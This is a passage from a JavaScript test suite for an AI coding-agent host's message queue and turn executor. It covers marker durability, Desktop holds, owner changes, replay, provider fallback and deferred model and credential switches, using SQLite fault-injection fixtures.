  const { maker } = createRealMarkerMaker(t, {
    abort: async () => {
      const fn = holdOnAbort;
      holdOnAbort = null;
      fn?.();
    },
    send: async () => {
      entered.resolve();
      try {
        await releaseSend.promise;
        throw new Error('transport interrupted after user stop under hold');
      } finally {
        sendSettled.resolve();
      }
    },
  });
  const h = createHarness({ ...task.deps, getMaker: () => maker });
  t.after(() => h.queue.dispose());
  holdOnAbort = () => h.queue.holdForDesktop('Desktop is using the profile');
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await entered.promise;
  await h.queue.stop(id);
  await settle();
  assert.equal(markEndedCalls, 0, 'abort pre-close must not write SQLite while Desktop holds the profile');
  assert.equal(isMarkerOpen(await task.marker()), true, JSON.stringify(await task.marker()));
  releaseSend.resolve();
  await sendSettled.promise;
  await settle();
  assert.equal(markEndedCalls, 0, 'finish after stop must also stay silent while Desktop holds the profile');
  assert.equal(isMarkerOpen(await task.marker()), true, JSON.stringify(await task.marker()));
  const released = await h.queue.releaseDesktopHold();
  assert.equal(released, true, `isTurnRunning=${h.queue.isTurnRunning(id)} isTurnRecovering=${h.queue.isTurnRecovering(id)} held=${h.queue.isHeldForDesktop()} projection=${JSON.stringify(h.queue.projection(id))}`);
  await settle();
  assert.equal(markEndedCalls, 1, 'releaseDesktopHold must flush the deferred stop marker end once');
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 0);
});

test('real send transaction: stop-time marker pre-close refuses writes after owner change', async t => {
  const id = 'real-tx-stop-preclose-owner-change';
  let markEndedCalls = 0;
  const task = await undispatchedMarkerTask(id, {
    markEnded: async (sessionId, at, _admission, assertUndispatched) => {
      markEndedCalls += 1;
      return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
    },
  });
  const entered = Promise.withResolvers();
  const releaseSend = Promise.withResolvers();
  const sendSettled = Promise.withResolvers();
  const { maker } = createRealMarkerMaker(t, {
    abort: async () => {
      configureHostOwner({ userDataDir: unitProfile, ownerId: 'other-owner-stop-race' });
      clearCurrentDbClient();
    },
    send: async () => {
      entered.resolve();
      try {
        await releaseSend.promise;
        throw new Error('transport interrupted after owner switch');
      } finally {
        sendSettled.resolve();
      }
    },
  });
  const h = createHarness({ ...task.deps, getOwner: getCurrentDbClientSnapshot, getMaker: () => maker });
  t.after(() => {
    signInUnitOwner();
    setCurrentDbClient(unitDatabase, 'input-queue-unit');
  });
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await entered.promise;
  await h.queue.stop(id);
  releaseSend.resolve();
  await sendSettled.promise;
  await settle();
  assert.equal(markEndedCalls, 0, 'stop pre-close must not write after owner change');
  assert.equal(isMarkerOpen(await task.marker()), true, JSON.stringify(await task.marker()));
  await assertOwnerChangedDisposal(h.queue.dispose());
});

test('real send transaction: drainLearnRevision waits for provider terminal after abort pre-closes the ordinary marker', async t => {
  const id = 'real-tx-drain-learn-waits-after-abort-preclose';
  const markEndedDone = Promise.withResolvers();
  const task = await undispatchedMarkerTask(id, {
    markEnded: async (sessionId, at, _admission, assertUndispatched) => {
      const result = await markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
      markEndedDone.resolve();
      return result;
    },
  });
  const { maker, handles } = createRealMarkerMaker(t, {
    abort: async () => {},
    send: async handle => {
      handle.running = true;
      handle.isTurnRunning = () => handle.running;
    },
  });
  const executor = createTurnExecutor({
    ...task.deps,
    getMaker: () => maker,
    hub: createEventHub(),
    isCurrent: () => true,
    assertCurrent() {},
    isStoppingRuntime: () => false,
    isCoordinatorErrorCurrent: () => true,
    publishCoordinatorProjection() {},
    statDirectory: async () => ({ isDirectory: () => true }),
    admitLocalRoute: async () => {},
    persistMessage: async () => {},
    onPersistenceError() {},
    onTurnDone() {},
    onTerminal() {},
  });
  t.after(() => executor.close(id, () => true).catch(() => {}));
  const outcome = await executor.send(id, 'revise skill', { agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp', providerId: 'xd', permissionMode: 'ask', planMode: false }, {});
  assert.equal(outcome?.dispatched, true);
  const session = maker.getSession(id);
  const handle = handles[0];
  assert.ok(session && handle);
  assert.equal(session.isTurnRunning(), true);
  let drainSettled = false;
  let drainError = null;
  const draining = executor.drainLearnRevision(session, new AbortController().signal, () => {}).then(
    () => { drainSettled = true; },
    err => { drainSettled = true; drainError = err; },
  );
  await markEndedDone.promise;
  await settle();
  assert.equal(drainSettled, false, `drainLearnRevision settled prematurely: ${drainError?.stack ?? drainError}`);
  assert.equal(await executor.learnRevisionSettled(session, {}), false);
  handle.running = false;
  handle.emit({ type: 'done', data: { result: 'stopped cleanly' } });
  await draining;
  assert.equal(drainError, null, `drainLearnRevision failed: ${drainError?.stack ?? drainError}`);
  assert.equal(session.isTurnRunning(), false);
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
});

test('real send transaction: non-shutdown undispatched rejection under Desktop hold or shutdown race never closes marker without an error row', async t => {
  const holdId = 'real-tx-undispatched-under-desktop-hold';
  const holdTask = await undispatchedMarkerTask(holdId);
  const enteredHold = Promise.withResolvers();
  const rejectHold = Promise.withResolvers();
  const settledHold = Promise.withResolvers();
  const { maker: holdMaker } = createRealMarkerMaker(t, {
    send: async () => {
      enteredHold.resolve();
      try {
        await rejectHold.promise;
        throw new TurnDispatchRejectedError('provider rejected during desktop hold');
      } finally {
        settledHold.resolve();
      }
    },
  });
  const h = createHarness({ ...holdTask.deps, getMaker: () => holdMaker });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue(holdId, { clientId: 'u-hold', text: 'held message' });
  await enteredHold.promise;
  h.queue.holdForDesktop('Desktop is using the profile');
  rejectHold.resolve();
  await settledHold.promise;
  await settle();
  assert.equal(h.persisted.filter(row => row.role === 'error').length, 0);
  assert.equal(isMarkerOpen(await holdTask.marker()), true, JSON.stringify(await holdTask.marker()));
  const released = await h.queue.releaseDesktopHold();
  assert.equal(released, true);
  await settle();
  assert.equal(h.persisted.filter(row => row.role === 'error').length, 0);
  assert.equal(isMarkerOpen(await holdTask.marker()), true, 'marker must stay open when no error row could be written under Desktop hold');
  assert.equal(await holdTask.restartContinuations(), 1);

  const raceId = 'real-tx-undispatched-shutdown-race-mid-mark-end';
  let stopping = false;
  let markEndedAttempts = 0;
  const raceErrors = [];
  const raceTask = await undispatchedMarkerTask(raceId, {
    markEnded: async (sessionId, at, _admission, assertUndispatched) => {
      markEndedAttempts += 1;
      if (markEndedAttempts === 1) stopping = true;
      return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
    },
  });
  const { maker: raceMaker } = createRealMarkerMaker(t, {
    send: async () => {
      throw new TurnDispatchRejectedError(`rejected with secret ${syntheticShutdownAnthropicToken}`);
    },
  });
  const raceExecutor = createTurnExecutor({
    ...raceTask.deps,
    getMaker: () => raceMaker,
    getAutoResume: () => ({
      createUserMessage: async (_sessionId, msg) => ({ id: 'm-race', clientId: msg.clientId }),
    }),
    hub: createEventHub(),
    isCurrent: () => true,
    assertCurrent() {},
    isStoppingRuntime: () => stopping,
    isCoordinatorErrorCurrent: () => true,
    publishCoordinatorProjection() {},
    statDirectory: async () => ({ isDirectory: () => true }),
    admitLocalRoute: async () => {},
    persistMessage: async (sessionId, row, opts) => {
      opts?.assertCommit?.();
      raceErrors.push({ sessionId, row });
    },
    onPersistenceError() {},
    onTurnDone() {},
    onTerminal() {},
  });
  t.after(() => raceExecutor.close(raceId, () => true).catch(() => {}));
  const raceOutcome = await raceExecutor.send(
    raceId,
    'race message',
    { agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp', providerId: 'xd', permissionMode: 'ask', planMode: false },
    { persistUserMessage: { clientId: 'u-race', content: { text: 'race message' }, autoResume: false } },
  );
  assert.equal(raceOutcome?.dispatched, false);
  assert.equal(markEndedAttempts, 2, 'first non-shutdown markEnded must abort on shutdown race and retry only after persisting shutdown error row');
  assert.equal(raceErrors.length, 1);
  assert.equal(raceErrors[0].row.role, 'error');
  assert.equal(typeof raceErrors[0].row.content.occurredAtMs, 'number');
  const raceMessage = raceErrors[0].row.content.message;
  assert.match(raceMessage, /rejected with secret/, 'shutdown error row must keep non-secret context');
  assert.equal(raceMessage.includes(syntheticShutdownAnthropicToken), false, 'shutdown error row must redact sensitive tokens');
  assert.equal(isMarkerOpen(await raceTask.marker()), false, JSON.stringify(await raceTask.marker()));
  assert.equal(await raceTask.restartContinuations(), 0);
});

test('real send transaction: failed undispatched marker close does not misclassify the next undispatched send as an interrupted turn, while preserving real interrupted and unknown-delivery markers', async t => {
  for (const mode of ['second-fails-rejected', 'second-fails-preparing', 'real-interrupted', 'unknown-delivery']) {
    const id = `real-tx-failed-close-next-send-${mode}`;
    let failFirstMarkEnded = mode === 'second-fails-rejected' || mode === 'second-fails-preparing';
    let markEndedCalls = 0;
    let sendAttempt = 0;
    const task = await undispatchedMarkerTask(id, {
      previousStart: mode === 'real-interrupted' ? Date.now() - 60_000 : null,
      markEnded: async (sessionId, at, _admission, assertUndispatched) => {
        markEndedCalls += 1;
        if (failFirstMarkEnded) {
          failFirstMarkEnded = false;
          throw new Error('SQLITE_BUSY: transient end write failure');
        }
        return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
      },
    });
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async () => {
        sendAttempt += 1;
        if (mode === 'unknown-delivery' && sendAttempt === 1) {
          throw new Error('transport error after provider dispatch');
        }
        throw new TurnDispatchRejectedError(`provider rejected send attempt ${sendAttempt}`);
      },
    });
    let failSecondPrepare = false;
    let prepareReadsToAllow = 0;
    let secondPrepareFailed = false;
    const h = createHarness({
      ...task.deps,
      getMaker: () => maker,
      readSession: async sessionId => {
        if (failSecondPrepare) {
          if (prepareReadsToAllow > 0) {
            prepareReadsToAllow -= 1;
            return task.deps.readSession(sessionId);
          }
          secondPrepareFailed = true;
          throw new Error('session unreadable during preparing');
        }
        return task.deps.readSession(sessionId);
      },
    });
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: 'u-1', text: 'first never dispatched' });
    await waitFor(() => sendAttempt === 1 && Boolean(h.queue.projection(id).error) && !h.queue.projection(id).turnInProgress
      && (!(mode === 'second-fails-rejected' || mode === 'second-fails-preparing') || markEndedCalls === 1));
    assert.equal(handles[0]?.sent.length ?? 0, 0, `mode=${mode}`);
    assert.equal(task.state.markerWritten, 1, `mode=${mode}`);
    assert.equal(isMarkerOpen(await task.marker()), true, `mode=${mode} marker should remain open after send 1`);
    if (mode === 'second-fails-preparing') {
      failSecondPrepare = true;
      prepareReadsToAllow = 1;
    }
    await h.queue.enqueue(id, { clientId: 'u-2', text: 'second never dispatched' });
    await waitFor(() => !h.queue.projection(id).turnInProgress
      && (mode === 'second-fails-preparing'
        ? secondPrepareFailed && markEndedCalls >= 2
        : sendAttempt === 2 && (mode !== 'second-fails-rejected' || markEndedCalls >= 2)));
    failSecondPrepare = false;
    await h.queue.dispose();
    await settle();
    if (mode === 'second-fails-rejected' || mode === 'second-fails-preparing') {
      assert.equal(sendAttempt, mode === 'second-fails-preparing' ? 1 : 2, `mode=${mode}`);
      assert.equal(task.state.markerWritten, mode === 'second-fails-preparing' ? 1 : 2, `mode=${mode}`);
      assert.ok(markEndedCalls >= 2, `mode=${mode} expected second send to retry closing marker, got markEndedCalls=${markEndedCalls}`);
      assert.equal(isMarkerOpen(await task.marker()), false, `mode=${mode} marker=${JSON.stringify(await task.marker())}`);
      assert.equal(await task.restartContinuations(), 0, `mode=${mode} cold restart must not auto-continue never-dispatched sends`);
    } else {
      assert.equal(sendAttempt, 2, `mode=${mode}`);
      assert.equal(markEndedCalls, 0, `mode=${mode} must not close real interrupted or unknown-delivery marker`);
      assert.equal(isMarkerOpen(await task.marker()), true, `mode=${mode} marker=${JSON.stringify(await task.marker())}`);
      assert.equal(await task.restartContinuations(), 1, `mode=${mode} cold restart must still resume once`);
    }
  }
});

test('real send transaction: replay settles undispatched failures, preserves unknown/interrupted markers, and closes after delivery', async t => {
  for (const mode of ['undispatched', 'rejected', 'interrupted-rejected', 'cancelled-rejected', 'interrupted-cancelled-rejected', 'unknown', 'shutdown-unknown', 'delivered', 'interrupted-undispatched']) {
    const id = `real-tx-replay-${mode}`;
    const task = await undispatchedMarkerTask(id, {
      previousStart: mode.startsWith('interrupted-') ? Date.now() - 60_000 : null,
    });
    const controller = new AbortController();
    const { maker, handles } = createRealMarkerMaker(t, {
      send: async (handle, msg) => {
        if (mode === 'rejected' || mode === 'interrupted-rejected') throw new TurnDispatchRejectedError('replay rejected before dispatch');
        if (mode === 'cancelled-rejected' || mode === 'interrupted-cancelled-rejected') {
          controller.abort(new Error('replay cancelled before acceptance'));
          throw new TurnDispatchRejectedError('pi send cancelled before acceptance');
        }
        if (mode === 'unknown') throw new Error('replay transport error');
        if (mode === 'shutdown-unknown') {
          controller.abort(new Error('service stopping'));
          throw new Error('replay transport interrupted mid-send');
        }
        handle.sent.push(msg);
      },
    });
    if (mode === 'undispatched' || mode === 'interrupted-undispatched') {
      const create = maker.createSession.bind(maker);
      maker.createSession = async (...args) => {
        const session = await create(...args);
        session.setTurnLifecycleObserver({
          beforeProviderStart() {},
          onDispatching() { throw new Error('replay observer veto'); },
          onUndispatched() {},
          onTerminal() {},
        });
        return session;
      };
    }
    const executor = createTurnExecutor({
      ...task.deps,
      getMaker: () => maker,
      assertCurrent() {},
      isCurrent: () => true,
      isStoppingRuntime: () => mode === 'shutdown-unknown' && controller.signal.aborted,
      isCoordinatorErrorCurrent: () => true,
      publishCoordinatorProjection() {},
      onPersistenceError: error => { throw error; },
      onTerminal() {},
      onTurnDone() {},
      statDirectory: async () => ({ isDirectory: () => true }),
      admitLocalRoute: async () => {},
      persistMessage: async () => {},
      hub: { publish() {} },
    });
    t.after(() => executor.close(id));
    const createOpts = { agentKind: 'claude-code', model: 'stored-model', workingDir: '/tmp', providerId: 'xd', permissionMode: 'ask', planMode: false };
    if (mode === 'delivered') {
      const result = await executor.replay(id, 'replayed prompt', createOpts);
      assert.equal(result.accepted, true);
      assert.equal(handles[0]?.sent.length, 1);
      assert.equal(isMarkerOpen(await task.marker()), true);
      handles[0].emit({ type: 'done', data: { status: 'completed' } });
      await waitFor(() => !executor.isRunning(id));
      await settle();
      assert.equal(isMarkerOpen(await task.marker()), false);
      assert.equal(await task.restartContinuations(), 0);
    } else if (mode === 'rejected' || mode === 'interrupted-rejected' || mode === 'cancelled-rejected' || mode === 'interrupted-cancelled-rejected' || mode === 'shutdown-unknown') {
      const withSignal = mode === 'shutdown-unknown' || mode === 'cancelled-rejected' || mode === 'interrupted-cancelled-rejected';
      const result = await executor.replay(id, 'replayed prompt', createOpts, withSignal ? { signal: controller.signal } : {});
      assert.equal(result.accepted, false);
      if (withSignal) assert.equal(result.reason, 'cancelled-before-dispatch');
      assert.equal(handles[0]?.sent.length ?? 0, 0);
      const expectOpen = mode !== 'rejected' && mode !== 'cancelled-rejected';
      assert.equal(isMarkerOpen(await task.marker()), expectOpen, `mode=${mode} ${JSON.stringify(await task.marker())}`);
      assert.equal(await task.restartContinuations(), expectOpen ? 1 : 0, `mode=${mode}`);
    } else {
      await assert.rejects(executor.replay(id, 'replayed prompt', createOpts));
      assert.equal(handles[0]?.sent.length ?? 0, 0);
      const expectOpen = mode === 'unknown' || mode === 'interrupted-undispatched';
      assert.equal(isMarkerOpen(await task.marker()), expectOpen, `mode=${mode} ${JSON.stringify(await task.marker())}`);
      assert.equal(await task.restartContinuations(), expectOpen ? 1 : 0, `mode=${mode}`);
    }
  }
});

function providePiWindows(r) {
  const create = r.h.maker.createSession;
  r.h.maker.createSession = async options => {
    const session = await create(options);
    session.previewModelSwitch = async model => ({ action: 'hot', targetContextWindow: SWITCH_WINDOWS[model], windowVerified: true });
    session.getUsageSnapshot = () => ({ contextTokens: 0, tokenUsage: 0, contextWindow: SWITCH_WINDOWS[session.model], costUsd: 0 });
    return session;
  };
}

function runtimeCancellations(r, id) {
  const persisted = r.db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND role = 'error'").all(id)
    .map(row => JSON.parse(row.content)).filter(error => error.reason === 'runtime-selection-cancelled');
  const surfaced = r.h.events.filter(event => event.sessionId === id && event.type === 'error'
    && event.data?.reason === 'runtime-selection-cancelled');
  return { history: persisted.length, surfaced: surfaced.length };
}

async function interruptedFallbackTask(t, id, agent, queue = {}) {
  const r = await modelChangeRuntime(t, { agent, queue: { hasAssistantProgressAfter: async () => true, ...queue } });
  if (agent === 'pi') providePiWindows(r);
  const twoProviders = ['prov-a', 'prov-b'].map(id => ({ ...switchViews(agent)[0], id }));
  r.views.current = twoProviders;
  writeFileSync(path.join(r.db.root, 'profile', 'session-runtime-fallback-settings.json'), JSON.stringify({ enabled: true }));
  await r.createTask(id);
  await r.h.queue.enqueue(id, { clientId: 'fb-1', text: 'long job' });
  await waitFor(() => r.h.maker.sessions.get(id)?.sent.length === 1);
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  const interrupt = async session => {
    const token = session.sendOptions.at(-1)?.turnAttemptToken;
    const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId,
      ...(typeof token === 'number' ? { turnAttemptToken: token } : {}) };
    session.emit({ type: 'text', data: { text: 'half done', isFinal: true }, ...stamp });
    session.emit({ type: 'error', data: INTERRUPTION, ...stamp });
    await settle();
  };
  const advanceUntil = async (ready, what) => {
    for (let i = 0; i < 200 && !ready(); i += 1) { t.mock.timers.tick(500); await settle(); }
    await settleUntil(ready, what);
  };
  const resumed = async (before, sent) => {
    const ready = () => {
      const now = r.h.maker.sessions.get(id);
      return Boolean(now && (now !== before ? now.sent.length >= 1 : now.sent.length >= sent));
    };
    await advanceUntil(ready, 'the resume reached the engine');
    return r.h.maker.sessions.get(id);
  };
  return { r, interrupt, resumed, advanceUntil };
}

test('a message still sends when the task model cannot be restored, and the log carries only a code', async t => {
  const logs = [];
  const r = await modelChangeRuntime(t, { log: { warn: (message, details) => logs.push([message, details]) } });
  const id = 'restore-deferred';
  await r.createTask(id);
  const baseline = JSON.stringify({ scopeId: 'first', agentKind: 'claude-code', agentDeviceId: null, model: 'small',
    providerId: 'prov-a', effort: null, fastMode: false });
  r.db.db.prepare('UPDATE sessions SET scheduled_model_baseline = ? WHERE id = ?').run(baseline, id);
  r.views.beforeList = async () => { r.views.beforeList = undefined; throw new Error('private diagnostic text'); };
  await r.selection.applyPendingAgentSwitch(id);
  assert.deepEqual(logs, [['scheduled model baseline kept; sending on the current route', { sessionId: id, code: 'Error' }]]);
  assert.deepEqual([r.row(id).model, r.row(id).scheduled_model_baseline], ['big', baseline]);
});

test('runtime control inputs: local picker and engine choices wait for a send, effort alone applies directly', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'local-runtime-choices';
  const models = ['big', 'small'].map(model => ({ ...switchModel(model), efforts: ['medium', 'high'], defaultEffort: 'medium' }));
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('claude-code')[0], id: provider,
    agents: ['claude-code', 'codex'], models: { 'claude-code': models, codex: [switchModel('gpt-x')] } }));
  const control = () => getSessionRuntimeControlSnapshot(id).pending;
  const end = async live => {
    live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
    await settleUntil(() => !r.h.queue.isTurnRunning(id), 'the running turn ended');
  };
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'one', text: 'one' });
  const first = r.h.maker.getSession(id);
  await r.selection.setEffort(id, 'high');
  assert.deepEqual([control(), first.options.effort, r.row(id).effort], [null, 'high', 'high']);
  const picked = await r.selection.setModel(id, 'small', 'prov-b', undefined, undefined);
  assert.equal(picked.pendingUntilSend, true);
  await r.selection.setEffort(id, 'medium');
  await end(first);
  assert.deepEqual([control(), r.selection.projectIntent(id)?.effort, r.row(id).model], [null, 'medium', 'big']);
  await r.h.queue.enqueue(id, { clientId: 'two', text: 'two' });
  await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('two'), 'the model pick landed on the second turn');
  const second = r.h.maker.getSession(id);
  assert.deepEqual([second.model, r.row(id).provider_id, r.row(id).effort], ['small', 'prov-b', 'medium']);
  const engine = await r.selection.switchAgent({ sessionId: id, targetAgentKind: 'codex', model: 'gpt-x', providerId: 'prov-b' });
  assert.equal(engine.deferred, true);
  await end(second);
  assert.deepEqual([control(), r.selection.projectIntent(id)?.targetAgentKind, r.row(id).agent_kind], [null, 'codex', 'cc']);
  await r.h.queue.enqueue(id, { clientId: 'three', text: 'three' });
  await settleUntil(() => r.h.maker.getSession(id)?.sent.some(text => text.endsWith('three')) || r.h.queue.projection(id).error, 'the third input settled');
  assert.equal(r.h.queue.projection(id).error ?? null, null);
  assert.deepEqual([r.h.maker.getSession(id).agentKind, r.h.maker.getSession(id).model, control()], ['codex', 'gpt-x', null]);
});

test('auto-resume route switch: the second interruption resumes on another provider when the setting is on', { timeout: 30_000 }, async t => {
  const { r, interrupt, resumed } = await interruptedFallbackTask(t, 'fb', 'claude-code');
  const first = r.h.maker.sessions.get('fb');
  await interrupt(first);
  const second = await resumed(first, 2);
  assert.equal(second, first, 'the first resume stays on the route');
  assert.equal(second.options.providerId, 'prov-a');
  await interrupt(second);
  const third = await resumed(second, 3);
  assert.notEqual(third, second, 'the second resume runs on a rebuilt runtime');
  assert.equal(third.options.providerId, 'prov-b', 'the resume runs on the sibling provider');
  assert.equal(r.row('fb').provider_id, 'prov-a', 'the task row keeps its saved provider');
});

for (const boundary of [
  'SQLite rollback', 'close failure', 'no available route', 'reroute', 'newer choice', 'owner changed',
  'split effort failure', 'split Fast failure', 'another window effort failure',
  'late effort success', 'late Fast success', 'independent axes without an atomic payload',
  'explicit default effort and Fast off', 'archive',
  'N3 SQLITE_FULL', 'N3 SQLITE_READONLY', 'N3 SQLITE_BUSY', 'N3 committed then threw',
  'N3 mixed readback', 'N3 unreadable then refused', 'N5 refusal readback temporarily unavailable',
]) {
  test(`deferred credential choice keeps the Host route until settlement: ${boundary}`, async t => {
    t = lifoCleanup(t);
    const agent = boundary.includes('Fast') || boundary === 'independent axes without an atomic payload' ? 'codex' : 'claude-code';
    const logs = [];
    const r = await modelChangeRuntime(t, { agent, log: {
      info: (message, details) => logs.push([message, details]),
      warn: (message, details) => logs.push([message, details]),
      error: (message, details) => logs.push([message, details]),
    } });
    const id = 'deferred-credential-route';
    const models = ['big', 'small'].map(model => ({ ...switchModel(model),
      efforts: ['medium', 'high'], defaultEffort: 'medium', supportsFastMode: true }));
    r.views.current = ['prov-a', 'prov-b', 'prov-c'].map(provider => ({
      ...switchViews(agent)[0], id: provider, models: { [agent]: models },
    }));
    await r.createTask(id);
    await r.selection.setEffort(id, 'high');
    const defaults = boundary === 'explicit default effort and Fast off';
    if (defaults) await r.selection.setFastMode(id, true);
    await enqueue(r.h, id, { clientId: 'work', text: 'work' });
    const live = r.h.maker.getSession(id);
    live.requiresModelSwitchRebuild = async () => true;
    const explicit = !boundary.startsWith('split') && boundary !== 'independent axes without an atomic payload';
    const read = () => {
      const row = r.row(id);
      return { model: row.model, providerId: row.provider_id, effort: row.effort, fastMode: row.fast_mode === 1 };
    };
    const old = read();
    const pick = async providerId => r.selection.setModel(id, 'small', providerId, undefined,
      explicit ? { effort: defaults ? null : 'medium', fastMode: !defaults } : undefined);
    const landWhileBusy = async provider => {
      assert.equal((await pick(provider)).pendingUntilSend, true);
      const running = live.isTurnRunning.bind(live);
      let checks = 0;
      live.isTurnRunning = () => ++checks === 1 ? false : running();
      try {
        await assert.rejects(r.selection.applyPendingAgentSwitch(id), CredentialModeSwitchBusyError);
      } finally {
        live.isTurnRunning = running;
      }
      assert.equal(r.selection.hasPendingCredentialSwitch(id), true);
      assert.deepEqual(read(), old);
      assert.equal(getSessionProvider(id), 'prov-a');
      assert.equal(r.h.maker.getSession(id), live);
      assert.equal(r.selection.projectIntent(id)?.providerId, provider);
    };
    const events = kind => r.h.events.filter(e => e.channel === `maker:session-credential-switch-${kind}` && e.payload.sessionId === id);
    await landWhileBusy('prov-b');
    if (boundary === 'newer choice') await landWhileBusy('prov-c');
    assert.ok(!r.h.events.some(e => e.type === 'session_changed' && e.sessionId === id &&
      [e.patch?.providerId, e.patch?.runtimeEffective?.providerId].some(id => id === 'prov-b' || id === 'prov-c')));
    const remoteSetter = (channel, call) => runDeviceLinkInvokeContext({
      controllerDeviceId: 'owner-phone', controllerPlatform: 'ios', channel,
    }, call);
    if (boundary === 'split effort failure') {
      await remoteSetter('maker:set-effort', () => r.selection.setEffort(id, 'medium'));
    } else if (boundary === 'another window effort failure') {
      await r.selection.setEffort(id, 'medium');
    } else if (boundary === 'late effort success') {
      await r.selection.setEffort(id, 'medium');
      await r.selection.setEffort(id, 'high');
    }
    if (boundary === 'split Fast failure' || boundary === 'independent axes without an atomic payload') {
      await remoteSetter('maker:set-fast-mode', () => r.selection.setFastMode(id, true));
    } else if (boundary === 'late Fast success') {
      await r.selection.setFastMode(id, false);
    }
    const beforeSettlement = read();
    if (!['owner changed', 'archive'].includes(boundary)) {
      await r.h.queue.enqueue(id, { clientId: 'followup', text: 'followup' });
      assert.deepEqual(live.sent, ['work'], 'the in-flight turn still uses the old settings');
    }

    if (boundary === 'archive') {
      t.after(bindHostSessionRuntimeHooks(r.selection));
      await taskListUpdate(r)(id, { status: 'archived' });
      assert.equal(r.row(id).status, 'archived');
      assert.equal(r.selection.hasPendingCredentialSwitch(id), false);
      assert.equal(r.selection.projectIntent(id), null);
      await r.selection.onTurnSettled(id);
      assert.deepEqual(read(), old);
      assert.deepEqual(live.sent, ['work']);
      assert.deepEqual([events('failed').length, events('applied').length], [0, 0]);
      return;
    }
    if (boundary === 'no available route') r.views.current = [];
    if (boundary === 'reroute') {
      r.views.current = r.views.current.map(view => view.id === 'prov-b' ? {
        ...view,
        models: { [agent]: models.map(model => model.id === 'small' ? { ...model, disabled: true } : model) },
      } : view);
    }
    const entered = Promise.withResolvers();
    const resume = Promise.withResolvers();
    t.after(() => resume.resolve());
    if (boundary === 'owner changed') r.views.beforeList = async () => { entered.resolve(); await resume.promise; };
    if (boundary === 'close failure') {
      const close = r.h.maker.closeSession.bind(r.h.maker);
      r.h.maker.closeSession = async (...args) => {
        r.h.maker.closeSession = close;
        throw new Error('fixture native close failed before any SQLite write');
      };
    }
    const db = r.db.db;
    const mixed = boundary === 'N3 mixed readback';
    if (mixed || boundary === 'N3 committed then threw') {
      db.exec(`CREATE TEMP TRIGGER reject_after_updating_route AFTER UPDATE OF provider_id ON sessions
        WHEN NEW.provider_id = 'prov-b' AND OLD.provider_id IS NOT NEW.provider_id BEGIN
        ${mixed ? "UPDATE sessions SET effort = 'low' WHERE id = NEW.id;" : ''}
        SELECT RAISE(FAIL, 'fixture throws after the row update'); END`);
    }
    const sqliteCode = boundary.startsWith('N3 SQLITE_') ? boundary.slice(3) :
      boundary === 'N3 unreadable then refused' ? 'SQLITE_READONLY' : undefined;
    const readbackUnavailable = boundary === 'N5 refusal readback temporarily unavailable';
    if (readbackUnavailable) r.views.current = [];
    const faults = [];
    let denyReadback = boundary === 'N3 unreadable then refused' || readbackUnavailable;
    if (sqliteCode || readbackUnavailable) {
      const busyConnection = sqliteCode === 'SQLITE_BUSY' ? new Database(db.name, { timeout: 0 }) : null;
      if (sqliteCode === 'SQLITE_FULL') {
        db.exec(`CREATE TABLE fixture_capacity (value BLOB);
          CREATE TEMP TRIGGER exhaust_capacity BEFORE UPDATE OF provider_id ON sessions
          WHEN NEW.provider_id = 'prov-b' BEGIN INSERT INTO fixture_capacity VALUES (zeroblob(4194304)); END`);
      }
      const prepare = db.prepare.bind(db);
      db.prepare = sql => {
        if (denyReadback && (readbackUnavailable || faults.length) &&
            /^select "created_at", "status", "model".*"scheduled_model_baseline"/i.test(sql)) {
          faults.push('readback unavailable');
          throw new Error('fixture cannot read back the task settings');
        }
        const statement = prepare(sql);
        if (sqliteCode && /^update "sessions" set /i.test(sql) &&
            sql.includes('"provider_id" = ?') && sql.includes('"sessions"."created_at" = ?')) {
          const run = statement.run.bind(statement);
          statement.run = (...args) => {
            const priorCapacity = db.pragma('max_page_count', { simple: true });
            const priorTimeout = db.pragma('busy_timeout', { simple: true });
            if (sqliteCode === 'SQLITE_FULL') db.pragma(`max_page_count = ${db.pragma('page_count', { simple: true })}`);
            if (sqliteCode === 'SQLITE_READONLY') db.pragma('query_only = ON');
            if (busyConnection) {
              busyConnection.exec('BEGIN IMMEDIATE');
              db.pragma('busy_timeout = 0');
            }
            try {
              return run(...args);
            } catch (error) {
              faults.push(error.code);
              throw error;
            } finally {
              if (busyConnection) {
                busyConnection.exec('ROLLBACK');
                db.pragma(`busy_timeout = ${priorTimeout}`);
              }
              if (sqliteCode === 'SQLITE_READONLY') db.pragma('query_only = OFF');
              if (sqliteCode === 'SQLITE_FULL') db.pragma(`max_page_count = ${priorCapacity}`);
            }
          };
        }
        return statement;
      };
      t.after(() => { db.prepare = prepare; busyConnection?.close(); });
    }
    const rollback = (boundary.endsWith(' failure') && boundary !== 'close failure') || boundary === 'SQLite rollback';
    if (rollback) r.db.db.exec(`CREATE TEMP TRIGGER reject_deferred_route BEFORE UPDATE OF provider_id ON sessions
      WHEN NEW.provider_id = 'prov-b' BEGIN SELECT RAISE(ABORT, 'fixture write rolled back'); END`);
    const patchStart = r.h.events.length;
    live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
    if (boundary === 'owner changed') {
      await entered.promise;
      const profile = path.join(r.db.root, 'profile');
      configureHostOwner({ userDataDir: profile, ownerId: null });
      configureHostOwner({ userDataDir: profile, ownerId: 'another-owner' });
      resume.resolve();
      await r.selection.onTurnSettled(id);
